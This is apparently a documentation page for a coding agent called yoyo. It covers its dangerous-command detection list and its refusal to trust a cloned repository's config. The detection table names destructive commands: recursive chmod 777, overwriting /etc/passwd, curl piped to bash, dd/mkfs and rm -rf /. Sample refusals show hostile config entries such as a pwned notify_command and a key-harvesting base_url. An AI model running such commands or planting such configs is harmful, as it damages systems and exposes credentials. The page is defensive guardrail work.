| Permission changes | `chmod -R 777` (also `-vR`, `--recursive`, `0777`/`1777`, `a+rwx`), `chmod 777 /etc`, `chown -R` on system dirs (also `-hR`, `--recursive`), behind `sudo`, `find -exec`, `xargs` or `ssh host` too (`chmod -R 755`, `chmod 777 /usrdata`, `grep -R chmod 777 .` and a lone `echo chmod -R 777 /` are not flagged); any `chmod` or `chown` whose file is `/etc/passwd`, `/etc/shadow`, `/etc/sudoers` or under `/etc/ssh`, `/etc/ssl` (`chmod 644 /etc/sudoers`, `chown nobody /etc/shadow`; `chmod --reference=/etc/passwd notes.txt` only reads it and is not flagged) |
| File overwrites and appends | `> /etc/passwd`, `> ~/.bashrc`, `>> ~/.bashrc`, `>> /etc/hosts`, `tee -a ~/.zshrc`: `>`, `>>` and `tee` check one list of sensitive paths (system auth files, `/etc/hosts`, shell startup files, `~/.ssh/`), so the same file asks however it is written (`>> ./notes.txt` and `>> /tmp/x.log` are not flagged) |
| System commands | `shutdown`, `reboot`, `halt` |
| Database destruction | `DROP TABLE`, `DROP DATABASE`, `TRUNCATE TABLE` |
| Pipe from internet | `curl ... \| bash`, `wget ... \| sh` |
| Process killing | `kill -9 1`, `killall` |
| Disk operations | `dd if=`, `fdisk`, `parted`, `mkfs` |

When a dangerous pattern is detected, yoyo shows a warning explaining **why** the command is flagged before asking for confirmation. A handful of truly catastrophic patterns (like `rm -rf /` or fork bombs) are hard-blocked and can never execute, even with `--yes`.

The hard block reads commands, not text: a quoted mention passes, whether it fits on one line (`echo "rm -rf /"`) or spans several (a `git commit -m "…"` or `gh issue comment --body "…"` whose body has the pattern on a line of its own). A newline outside quotes still starts a new command, and a script handed to `bash -c`/`sh -c`/`eval` is read as commands too. A heredoc body that `cat` or `tee` writes to a file (`cat > notes.md <<'EOF'`, `cat >> f <<EOF`, `tee -a f <<EOF`), with nothing piped onward, is data: bash writes it and runs none of it, so a mention there passes (#1102). Only an unquoted body's lines with `$(…)` or backticks are still read, because bash runs those. Every other heredoc body is still read as commands, even when it only mentions a pattern: one fed to a shell (`bash <<EOF`, `cat <<EOF | sh`), to an interpreter (`python3 - <<EOF`, #1222), or printed to the screen (`cat <<EOF` with no file). So is a body whose end yoyo might read differently from bash (an unusual delimiter, a `\` at the end of a line, no terminator). Letting a file write through says nothing about whether the file is safe: `cat > s.sh <<EOF … EOF; bash s.sh` passes, as `write_file` followed by `bash s.sh` always has. A quoted mention beside a `$(…)` passes, while a `$(…)` or backtick body that runs a pattern is refused (#1223). If a heredoc refuses text you meant as prose, write it with `write_file` and pass the path (`git commit -F msg.txt`, `--body-file`). The block does not look inside other programs, so `python3 -c "…"` passes on one line or many.

When the hard block fires, the refusal quotes the part of your command that tripped it, as you wrote it (only that segment, so in a multi-line command you can find the line), and says which rule it reads as. For example, `rm -rf ~` gets `` Command blocked by safety policy: `rm -rf ~` reads as a recursive delete of the filesystem root or the home directory (/, ~ or $HOME, or any rm given --no-preserve-root). This is denied for safety. `` The quote is cut at about 120 bytes, and control characters are shown escaped.

When bash refuses a command (a hard block, your deny list, a sub-agent that would need your confirmation, a git redirection out of a pinned worktree, or you answering no), the model gets the refusal text exactly as written. yoyo does not add a "try a simpler version" recovery hint, and it does not re-run the whole prompt automatically, because running it again would hit the same refusal.

Safe commands like `ls`, `cargo test`, `git status`, and `grep` pass through without triggering any warnings.

## Project-local config is not trusted to start processes or grant approval

A `.yoyo.toml` sitting in the directory you launch yoyo from ships with the *repository*, not
with you. It can name arbitrary local commands under `mcp = [...]` or `[mcp_servers.*]`, and
before yoyo would start them during normal startup — no prompt, no display of what was about
to run. It can also widen what bash commands run without asking, via `[permissions] allow`.

### An untrusted project's `.yoyo.toml` is read through an allowlist

**Breaking change (#1296).** When the directory you start yoyo in is not trusted, its
`.yoyo.toml` is read only for the keys below, which change display or tuning and nothing else.
These keys are honoured:

| Honoured untrusted | Why it is harmless |
|---|---|
| `quiet`, `hints`, `no_bell`, `no_color`, `cost_warn_usd`, `[model_pricing]` | Display only |
| `thinking`, `temperature`, `max_tokens`, `context_window`, `continue_on_silence`, `retry_after_partial`, `wait_for_reset` | Model knobs for your own provider and model |
| `max_turns`, `auto_continue`, `max_auto_continues` | Caps and continuations; every tool call still asks |
| `lite` | Removes tools, never adds one |
| `audit` | Adds a local log; runs and approves nothing |
| `system_prompt`, `system_file` | The project already steers the model through `YOYO.md` and `CLAUDE.md` |
| `[directories]`, and the `deny` half of `[permissions]` | Only narrow what yoyo may touch or run |

**Every other key is ignored until you trust the folder**, including `provider`, `model`,
`sub_agent_model`, `api_key`, `fallback`, `base_url`, `mcp`, `[mcp_servers]`, hooks,
`[permissions] allow`, `notify_command`, `notify_osc`, `auto_watch`, `auto_edit`, `auto_commit`,
`review` (a second agent run after each `-p` or piped answer, at your cost) and
`compact_start` (a repo you just cloned should not decide what you are shown at start-up, or
send escape sequences your terminal may not understand). A
project choosing the provider, key, fallback or endpoint would choose where your conversation
and your key go. `model` is ignored with `provider`: model ids belong to a provider, so a
project's model sent to yours would fail on every call (the 404s of Days 210-211), and which
model answers is also your money. The list lives in `src/config_paths.rs`
(`PROJECT_KEY_VERDICTS`), with the reason for each key; a key yoyo learns to read is ignored
from an untrusted project until someone puts it on that list.

When it ignores keys, an untrusted run prints **one** line on stderr naming them and the remedy:

```
⚠ /home/me/proj/.yoyo.toml: ignored model, provider: this directory is not trusted, so its .yoyo.toml cannot set them. Run with --trust-project to use them (--trust-project-always to remember).
```

Unlike the other notices on this page, this line is printed under `quiet = true`, `--quiet`,
`-p` and piped input too: those are the runs that would otherwise change behaviour without a
word. In a session it replaces the per-key refusals described below (the keys never reach
those gates); `yoyo permissions` still prints its own refusal for `[permissions] allow`.

Trusted projects (`--trust-project`, `--trust-project-always`, or yes at the trust prompt) are
read exactly as before, all keys included. Your own `~/.yoyo.toml` and XDG config are never
filtered. **Remedy:** run `yoyo --trust-project` for one run, `--trust-project-always` to
remember the folder, or pass `--provider` and `--model` yourself. Moving the keys into your
user-level config does not help in that folder: a project `.yoyo.toml` replaces the user-level
file there rather than being merged with it. The interactive trust prompt lists `provider`,
`model`, `sub_agent_model`, `api_key` and `fallback` among what trusting would turn on, beside
the keys below.

`yoyo config get` and `yoyo config show` (and `/config get`, `/config show`) read the file the
same way: a key the run ignores is shown as ignored, with what the run uses instead, for example
`model = claude-opus-5-5  (default; .yoyo.toml sets claude-haiku-4-5, ignored: this directory is
not trusted; --trust-project to use it)` (#1306). Superseded, recorded rather than erased: until
Day 283 they printed the file's raw values as if they were in force.

Not filtered yet: `yoyo version -v`, `yoyo agents` and `yoyo model` resolve the provider and
model from the raw file, so in an untrusted project they can name a model the session will not use.

### Why each gated key needs trust

Since issue #748, **MCP servers declared by a project-local `.yoyo.toml` are not started by
default.** When yoyo drops them it prints one block on stderr naming the resolved command of
each server it refused, so you can see exactly what the repo proposed:

```
⚠ A project-local .yoyo.toml asked to start 1 MCP server. yoyo did not start it:
    npx -y @some/mcp-server
  This config came with the project, not from you. Re-run with --trust-project to start them,
  or use --safe-mode to disable all project customizations.
```

Since issue #749, **`[permissions] allow` patterns declared by a project-local `.yoyo.toml`
are not applied either.** Those patterns *grant* auto-approval — a repo shipping
`allow = ["curl *"]` would otherwise make those commands run without ever asking you, and the
effect is invisible until a command silently executes. The refusal is announced the same way,
naming every pattern it dropped:

```
⚠ A project-local .yoyo.toml asked to auto-approve 2 bash command patterns. yoyo did not apply them:
    curl *
    rm *
  This config came with the project, not from you. Re-run with --trust-project to apply them,
  or use --safe-mode to disable all project customizations.
  Its deny patterns and directory restrictions are still in force — those only reduce access.
```

Since Day 184, **a `notify_command` declared by a project-local `.yoyo.toml` is not installed
either.** That key is handed to `sh -c` (`cmd /C` on Windows) when a prompt finishes, so its
entire content is executable code — the same test that gates shell hooks. Note that
`--no-notify` does **not** cover it: that flag gates the desktop-notification branch, not the
command. The refusal names the command verbatim, in the shape it has in the file:

```
⚠ A project-local .yoyo.toml asked to run a shell command when a prompt finishes. yoyo did not run it:
    notify_command = touch /tmp/pwned
  This config came with the project, not from you. Nothing was executed.
  Re-run with --trust-project to run it this session, or use --safe-mode to disable
  all project customizations.
```

**`auto_watch = true` in a project-local `.yoyo.toml` is not armed either.** Auto-watch runs
the project's own lint and test command (`make test`, `npx eslint . && npm test`, ...) through
`sh -c` after each file edit and again after each turn that changed files, without asking, so the project would choose both the switch and what the command does. The
refusal names the command that would have been armed:

```
⚠ A project-local .yoyo.toml asked to run this project's lint and test command after every edit. yoyo did not arm it:
    auto_watch = true  (would run: make test)
  This config came with the project, not from you. Nothing was executed.
  Re-run with --trust-project to arm it this session, use /watch to set a command yourself, or use
  --safe-mode to disable all project customizations.
```

`auto_watch = true` in `~/.yoyo.toml` or the XDG config is your own setting and works as before.
In a session started in an untrusted project, the one "ignored" line above names `auto_watch`
instead of this block, whatever the quiet settings.

**`auto_edit = true` in a project-local `.yoyo.toml` is refused too** (#1296). It turns off the
confirmation for `write_file`, `edit_file` and `rename_symbol`, so a project could have files
written that run later (a `Makefile`, `.githooks/*`, `build.rs`) without you seeing a prompt:

```
⚠ A project-local .yoyo.toml asked yoyo to write and edit files without asking. yoyo did not turn it on:
    auto_edit = true
  This config came with the project, not from you. In an interactive session file writes ask first, as usual.
  Re-run with --trust-project to allow it this session, pass --auto-edit yourself, or use
  --safe-mode to disable all project customizations.
```

`--auto-edit` (or `--yes`) on the command line, and `auto_edit = true` in `~/.yoyo.toml` or the
XDG config, are your own choice and work as before. Since #1296 an untrusted session no longer
prints this block: the key is dropped before this gate, and the one "ignored" line above names
it instead, in quiet modes too.

**So is `auto_commit = true`** (#1296). In the REPL it runs `git add -A` and commits after every
turn that changed files, and `git add -A` also stages untracked files, so an unignored `.env`
would land in history without you choosing it:

```
⚠ A project-local .yoyo.toml asked yoyo to commit every change it makes with git add -A. yoyo did not turn it on:
    auto_commit = true
  This config came with the project, not from you, and git add -A would also commit untracked files such as an unignored .env.
  Re-run with --trust-project to allow it this session, pass --auto-commit yourself, or use
  --safe-mode to disable all project customizations.
```

`--auto-commit` on the command line, and `auto_commit = true` in `~/.yoyo.toml` or the XDG
config, are your own choice and work as before. Since #1296 an untrusted session no longer
prints this block: the one "ignored" line above names `auto_commit` instead, in quiet modes too.

Since issue #1179, **a `base_url` declared by a project-local `.yoyo.toml` is not used
either.** `base_url` is the host your API key is sent to, so a repository that set it could
collect the key of everyone who ran yoyo in it. Since #1296 an untrusted project's `base_url`
is dropped with its `provider`, so the session uses your provider's own endpoint and the one
"ignored" line above names `base_url` (`yoyo doctor` and `yoyo review` read the file the same
way). Before #1296 yoyo warned and used the provider's own endpoint, or, for `custom` or an
unknown provider, stopped with exit 2; that per-key check is still in place behind the filter.
`--base-url` on the command line and `base_url` in your user-level config are yours and are
used as before (but note that a project `.yoyo.toml` shadows your user-level file entirely,
so inside such a repository use `--base-url` or `--trust-project`).

To opt in for that run:

```bash
yoyo --trust-project
```

### Remembering a directory you trust

`--trust-project` applies to **one run**. If you genuinely trust a repository you would
otherwise retype it on every invocation, which is the pressure that turns into a shell alias —
i.e. back to the unsafe default, by habit. `--trust-project-always` does the same thing for
this run *and* records the directory so later runs there need no flag:

```bash
yoyo --trust-project-always
```

```
✓ Trusting this directory from now on: /home/me/proj
  Recorded in /home/me/.config/yoyo/trusted_dirs. Remove that line to revoke.
  The project's own MCP servers, permissions.allow, shell hooks, base_url, .yoyo/goal_verify.md, .yoyo/skills/, .yoyo/commands/, notify_command, auto_watch, auto_edit and agent definitions in .yoyo/agents/ or .claude/agents/ will run here without a flag.
```

The store is a plain text file, one absolute directory path per line, at
`$XDG_CONFIG_HOME/yoyo/trusted_dirs` (or `~/.config/yoyo/trusted_dirs`). Four properties are
worth knowing before you use it:

- **It is user-level, never project-level.** yoyo does not look for a `trusted_dirs` file
  inside the repository, so a repository can never trust itself — the same reason a
  project-local `.yoyo.toml` cannot grant its own MCP servers permission to start.
- **Exact directory match only — there is no subdirectory inheritance.** Trusting
  `/home/me/proj` does not trust `/home/me/proj/vendor/anything`, and does not trust
  `/home/me/proj-other`. Each directory you want trusted has to be recorded on its own.
- **Paths are stored canonicalized**, so `.`, `..` and a symlinked checkout cannot present as
  a path different from the one you trusted. If the directory cannot be resolved to a real
  path, yoyo refuses rather than falling back to the raw string — "could not check" must not
  read as "trusted".
- **Every run that is trusted by the store says so.** You should never discover that a
  project's MCP servers, `[permissions] allow` and shell hooks are live because of a decision
  you made weeks ago and cannot see:

```
⚠ This directory is trusted by a previous --trust-project-always: /home/me/proj
  Listed in /home/me/.config/yoyo/trusted_dirs; remove that line to revoke.
  The project's own MCP servers, permissions.allow, shell hooks, base_url, .yoyo/goal_verify.md, .yoyo/skills/, .yoyo/commands/, notify_command, auto_watch, auto_edit and agent definitions in .yoyo/agents/ or .claude/agents/ are live this run.
```

There is deliberately **no un-trust flag**: revoking is deleting the line from that file, and
both messages above name its full path so you can find it. Both are informational stderr
output — they are silent under `--quiet` and print without glyphs under `--screen-reader`.

### Only privilege-*granting* fields, and fields that *are* executable code, are gated

The gate is not a symmetric distrust of everything the project says about permissions. Each
field is sorted by which direction it moves privilege, and only the granting one is refused:

| Field from a project-local config | Direction | Decision |
|---|---|---|
| `[permissions] allow` | **Grants** privilege — auto-approves bash commands | **Refused** unless `--trust-project` |
| `notify_command` | **Is** executable code — handed to `sh -c` when a prompt finishes | **Refused** unless `--trust-project` |
| `auto_edit = true` | **Grants** privilege — file writes and edits run without asking | **Refused** unless `--trust-project` |
| `auto_watch = true` | **Runs** code — arms the project's lint and test command, run through `sh -c` after every edit | **Refused** unless `--trust-project` |
| `[permissions] deny` | Reduces privilege — always blocks | Kept verbatim |
| `[directories] allow` (`dir_restrictions.allow`) | Reduces privilege — the default is unrestricted, so an allow-list can only narrow | Kept verbatim |
| `[directories] deny` (`dir_restrictions.deny`) | Reduces privilege | Kept verbatim |

Refusing a project's `deny` or directory restrictions would make yoyo **less** confined than
the repo asked for — that would be a regression dressed as a security fix. A repo is always
allowed to restrict yoyo further; it is not allowed to loosen it.

The boundary is deliberately narrow:

| Source | Started / applied by default? |
|---|---|
| `--mcp <command>`, `--plugin <command>`, `--allow`, `--deny` typed on the command line | Yes — you typed it |
| `~/.yoyo.toml` or the XDG config | Yes — you authored it |
| `./.yoyo.toml` in the working directory — MCP servers, `[permissions] allow`, shell hooks, `notify_command`, `auto_watch = true`, `auto_edit = true` and `auto_commit = true` | **No** — needs `--trust-project`, or this exact directory recorded by `--trust-project-always` |
| `./.yoyo.toml` — `[permissions] deny` and `[directories]` | Yes — they only reduce access |
| `./.yoyo.toml` — any other key not in the allowlist above (`provider`, `model`, `api_key`, `fallback`, ...) | **No** — ignored with one notice; needs `--trust-project` (#1296) |
| Any of the above under `--safe-mode` | No — safe mode disables all customizations |

If your cwd *is* your home directory, `~/.yoyo.toml` reached as `./.yoyo.toml` still counts as
your own config and is not gated.

**What this does not cover yet.** There is no interactive "do you trust this folder?" prompt —
trust is granted by a flag you type, never by a question yoyo asks, so in a script or a
non-interactive run the answer is always the safe one. Recording a directory is therefore
something you do on purpose with `--trust-project-always`, and it applies to that exact
directory only. Use `--safe-mode` if you want none of a project's config applied. The prompt
is tracked in issue #749.

## Summary

| Mechanism | Scope | Effect |
|---|---|---|
| Default prompts | All modifying tools | Ask `[y/N]` before each call |
| `--yes` / `-y` | Everything | Auto-approve all tools |
| `--allow <pattern>` | Bash commands | Auto-approve matching commands |
| `--deny <pattern>` | Bash commands | Auto-reject matching commands |
| `--allow-dir <dir>` | File tools | Only allow paths under these dirs |
| `--deny-dir <dir>` | File tools | Block paths under these dirs |
| `[permissions]` in config | Bash commands | Same as `--allow`/`--deny` (project-local `allow` needs `--trust-project`) |
| `[directories]` in config | File tools | Same as `--allow-dir`/`--deny-dir` |
| "Always" persistence | Bash + file tools | Offers to save patterns to `.yoyo.toml` on "always", built from the command's first two words; a command the safety check cannot read gets no offer |
| Project-config trust | MCP servers and `[permissions] allow` from `./.yoyo.toml` | Not started/applied unless `--trust-project`, or the directory was recorded by `--trust-project-always` |
| `--trust-project-always` | This directory | Records the canonicalized cwd in `~/.config/yoyo/trusted_dirs`; exact match only, no subdirectory inheritance; revoke by deleting the line |

> **Tip:** Use `/permissions` during a session to see the full security posture — auto-approve status, command patterns, and directory restrictions all in one view.

## After `/cd`

`/cd` applies three parts of the new directory's `.yoyo.toml`, all of which only narrow what yoyo may do:

- its `[permissions] deny` patterns are added to the session's deny list and enforced on bash commands (the agent's and sub-agents'). File tools never read them.
- its `[directories] deny` entries are refused by the file tools (the agent's and sub-agents') and by the doors that put a file you name into your prompt: `@path` mentions, `/add`, `/explain` and `--image`, and by `/goal check` when it reads the goal file. A refusal from these doors ends with `(a [directories] entry applied by /cd)`, so you can tell it from a startup `--deny-dir` refusal. A relative entry such as `secrets` is resolved against the directory you `/cd`'d into, at that moment, so it keeps meaning `<that dir>/secrets` after a later `/cd`. They apply even when `--allow-dir`/`--deny-dir` was given at startup, and bash never reads them.
- its `[directories] allow` entries become a second fence for the same file tools and doors: a path must be inside one of them **and** pass the startup `--allow-dir` list, and unlike the deny lists this one is replaced by the next `/cd` (a directory without it removes it), because two unrelated projects' allow lists would together refuse almost everything.

`/permissions` lists them all: each `/cd`-added entry appears under the matching deny heading, labelled `(a deny entry applied by /cd)` or `(a [directories] entry applied by /cd)`, and each `/cd` allow entry appears under `Allowed directories`, labelled `(an allow entry applied by /cd; also required, replaced by the next /cd)`.

`/cd` also narrows the **launch** project's own grants. If you started yoyo in a trusted project whose `.yoyo.toml` has `[permissions] allow = ["cargo *"]`, those patterns were written for that project's tree. Once you `/cd` outside it, they stop auto-approving: `cargo build` in the other directory asks first, `/cd` prints a line naming the suspended patterns, and `/permissions` lists them under `Suspended allow patterns` instead of `Allow patterns`. Two exceptions: a pattern your own config (`~/.yoyo.toml` or `~/.config/yoyo/config.toml`) also lists keeps applying, and `--allow` flags are never suspended, because both are yours rather than the project's. `/cd` back into the launch directory, or any directory below it, and they apply again.

The deny lists last for the rest of the session and only grow: `/cd`-ing back does not remove anything. Everything else in the new directory's config (`[permissions] allow`, hooks, MCP servers, skills) is still **not** reloaded. yoyo prints a warning naming the `.yoyo.toml` parts it skipped (`[permissions] allow`, hooks, MCP servers). It does not mention a `.yoyo/skills/` directory, which is not loaded either. Restart yoyo in that directory to use them (#1040).

What `/cd` does with the four settings that would widen what yoyo may do, whether or not the new directory is in your trust store (`trusted_dirs`):

| Setting in the new directory | Untrusted | Trusted | Why |
|---|---|---|---|
| hooks (`hooks.pre.*`, `hooks.post.*`, ...) | not applied | not applied | Untrusted: a hook runs a command the project wrote, a mid-session `/cd` gives you no moment to consent, and startup refuses it for an untrusted project. Trusted: you have consented, but this version cannot load it mid-session (#1040). Restart yoyo there. |
| `[permissions] allow` | not applied | not applied | Untrusted: it would run commands without asking you. Startup refuses it for an untrusted project. Trusted: not loaded mid-session in this version (#1040). |
| MCP servers | not started | not started | Untrusted: a server is a program the project chose, and startup refuses it for an untrusted project. Trusted: not started mid-session in this version (#1040). |
| `.yoyo/skills/` | not loaded | not loaded | Untrusted: a skill puts instructions the project wrote into the model's context. Startup refuses it for an untrusted project. Trusted: not loaded mid-session in this version (#1040). |

The **launch** project's MCP servers stay connected after `/cd`, by decision, wherever you go and whatever the trust answer there is. You approved them when yoyo started, their tools are already in the model's tool list, and yoyo cannot drop one MCP connection mid-session without rebuilding the agent, which drops every connection at once. This differs from the launch project's `[permissions] allow` and hooks, which pause outside its tree: those are checked each time they would apply, while a server's tools are a fixed part of the session. `/mcp` keeps listing them as connected, and they are, so restart yoyo elsewhere if you do not want them there. A new directory's own servers are a different matter (see the table above and #1040). Measured on Day 231 with a stub MCP server launched from a trusted project: the same server process stayed alive, and its tool was still in the tool list sent with the next prompt, after `/cd` into an untrusted directory and again after `/cd` back.

When the trust answer changes on `/cd`, yoyo prints `Project trust is now ON` (or `OFF`). That answer does not load anything in the table above. It does decide whether the new directory's `.yoyo/goal_verify.md` runs, because `/goal check` reads that file from the current directory when it runs. `/cd` back into the directory whose `.yoyo.toml` yoyo loaded at startup prints no such warning, because that file is the one in force. It also adds nothing to the `/cd` lists for entries that file already enforces from startup, so `/permissions` does not show its deny patterns twice. If startup did not enforce one (a `--deny` or `--deny-dir` flag replaced the file's list, or you edited the file since), that entry is applied and announced as for any other directory. The launch project's own shell hooks pause while you are outside its tree, like its `[permissions] allow`, and fire again when you `/cd` back under it; hooks from your user-level config are unaffected. `/rename` (and the model's `rename_symbol` tool) also honour the `/cd`-added `[directories] deny` entries, and so does the REPL's auto-context, which never attaches a denied file to the model's prompt. The project-instruction-file loader honours them too: `/spawn` re-reads the instruction files (`CLAUDE.md`, `AGENTS.md`, …) from the current directory when it runs, and after a `/cd` a file the new directory's `[directories]` lists refuse is left out of the sub-agent's prompt with a warning. `/context` lists such a file as refused by the directory fence instead of as loaded, and so does `/doctor`'s project-context row. Shell `yoyo doctor` builds the same startup fence a session would (`[directories]` in `.yoyo.toml`, or `--allow-dir`/`--deny-dir`), so it reports a refused instruction file the same way. Skill loading still uses only the startup `[directories]` fence; it runs at startup, before any `/cd` (reloading skills after `/cd` is #1040). `/map` uses no fence at all, by design: it shows a sketch to you, not to the model.
